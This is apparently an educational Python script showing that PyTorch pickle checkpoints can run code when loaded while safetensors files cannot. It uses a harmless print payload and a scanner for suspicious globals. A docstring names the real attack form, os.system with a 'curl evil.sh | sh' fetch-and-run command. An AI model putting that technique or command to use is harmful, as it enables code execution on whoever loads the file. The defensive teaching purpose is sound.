"""Lesson 10.1 -- why a PyTorch .bin/.pt checkpoint can run code when loaded, and why safetensors cannot.

Builds a "checkpoint" whose pickle stream contains a callable (a HARMLESS print), then:
  1. torch.load(weights_only=False)  -> the callable RUNS during loading
  2. torch.load(weights_only=True)   -> refused (default since PyTorch 2.6)
  3. pickletools scan                -> lists every global the file would import (what picklescan-type tools do)
  4. safetensors                     -> a JSON header + raw bytes: there is nothing to execute

Run (CPU only, no model, writes two small files to a temp dir):
  ~/llm-lab/venv/Scripts/python modules/10-loading-models/code/pickle_safety_demo.py
"""
import io
import pickletools
import sys
import tempfile
from pathlib import Path


class Payload:
    """Any object can tell pickle how to rebuild it: 'call this function with these arguments'.
    A real attack returns (os.system, ("curl evil.sh | sh",)); we return a print."""

    def __reduce__(self):
        return (print, ("    !!! code embedded in the checkpoint just executed inside torch.load !!!",))


def globals_in_pickle(data: bytes) -> list[str]:
    """Every module.attribute the unpickler would import -- for a pure-tensor checkpoint only torch/collections."""
    found, strings = [], []
    for op, arg, _ in pickletools.genops(io.BytesIO(data)):
        if op.name in ("SHORT_BINUNICODE", "BINUNICODE", "UNICODE"):
            strings.append(arg)
        elif op.name == "GLOBAL":
            found.append(arg.replace(" ", "."))
        elif op.name == "STACK_GLOBAL" and len(strings) >= 2:
            found.append(f"{strings[-2]}.{strings[-1]}")
    return sorted(set(found))


def main():
    try:
        import torch
        from safetensors.torch import load_file, save_file
    except ImportError as e:
        sys.exit(f"Missing package ({e}). pip install torch safetensors")
    print(f"torch {torch.__version__}")
    tmp = Path(tempfile.mkdtemp(prefix="pickle_demo_"))
    ckpt = tmp / "model.pt"
    torch.save({"layer.weight": torch.randn(4, 4), "extra": Payload()}, ckpt)

    print("\n1) torch.load(weights_only=False):")
    torch.load(ckpt, weights_only=False)

    print("\n2) torch.load(weights_only=True):")
    try:
        torch.load(ckpt, weights_only=True)
        print("    loaded (unexpected)")
    except Exception as e:  # noqa: BLE001 - pickle.UnpicklingError in current torch
        print(f"    refused: {type(e).__name__}: {str(e).splitlines()[0][:150]}")

    print("\n3) globals referenced by the pickle inside the checkpoint:")
    import zipfile
    with zipfile.ZipFile(ckpt) as z:  # torch.save writes a zip; the pickle is <name>/data.pkl
        pkl = next(n for n in z.namelist() if n.endswith("data.pkl"))
        names = globals_in_pickle(z.read(pkl))
    for n in names:
        flag = "   <-- not a tensor rebuild function: SUSPICIOUS" if not n.startswith(("torch.", "collections.")) else ""
        print(f"    {n}{flag}")

    print("\n4) safetensors:")
    st = tmp / "model.safetensors"
    save_file({"layer.weight": torch.randn(4, 4)}, st)
    raw = st.read_bytes()
    n = int.from_bytes(raw[:8], "little")
    print(f"    header ({n} bytes of JSON): {raw[8:8 + n].decode()}")
    print(f"    then {len(raw) - 8 - n} bytes of raw float32 data; load_file -> {list(load_file(st))}")


if __name__ == "__main__":
    main()
